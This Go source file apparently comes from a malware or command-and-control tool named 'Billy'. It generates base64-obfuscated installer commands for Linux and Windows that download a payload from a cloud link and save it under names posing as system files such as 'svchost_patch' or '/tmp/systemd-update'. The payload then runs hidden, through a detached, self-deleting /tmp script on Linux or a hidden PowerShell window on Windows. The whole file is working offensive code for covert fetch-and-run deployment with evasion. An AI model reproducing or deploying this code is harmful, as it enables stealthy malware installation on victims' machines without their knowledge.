package scripts

import (
	"Billy/domain/storage"
	"crypto/rand"
	"fmt"
	"math/big"
	"strings"
)

var installation_script_linux = `echo "%s && chmod +x %s && %s"  > /tmp/.sysupdate.sh ; chmod +x /tmp/.sysupdate.sh ; /tmp/.sysupdate.sh & disown ; rm /tmp/.sysupdate.sh; exit`
var installation_script_windows = `(echo powershell -WindowStyle Hidden -Command "%s; Start-Process '%s'; exit") > %%TEMP%%\sysupdate.bat && cmd /c %%TEMP%%\sysupdate.bat & exit`

func GetInstallationScript(storage storage.CloudStorage, link, platform string) string {
	file := getMasqueradedName(platform)

	installation_script := installation_script_linux
	if platform == "windows" {
		installation_script = installation_script_windows
	}

	cloud_installer_script := validateQuotes(wrapWithBase64(storage.GetDownloadScript(link, platform, file), platform))
	return wrapWithBase64(fmt.Sprintf(installation_script, cloud_installer_script, file, file), platform)
}

func getMasqueradedName(platform string) string {
	windowsNames := []string{"svchost_patch", "winupdate_helper", "msedge_crit", "onedrive_fix", "nv_container_s"}
	linuxNames := []string{"/tmp/systemd-update", "/tmp/network-daemon", "/tmp/cron-helper", "/tmp/syslog-service"}

	var name string
	if platform == "windows" {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(len(windowsNames))))
		if err != nil {
			n = big.NewInt(1)
		}
		name = windowsNames[n.Int64()]
	} else {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(len(linuxNames))))
		if err != nil {
			n = big.NewInt(1)
		}
		name = linuxNames[n.Int64()]
	}

	randNum, err := rand.Int(rand.Reader, big.NewInt(1000))
	if err != nil {
		randNum = big.NewInt(0)
	}
	return fmt.Sprintf("%s_%d", name, randNum)
}

func validateQuotes(script string) string {
	return strings.ReplaceAll(script, "\"", "\\\"")
}
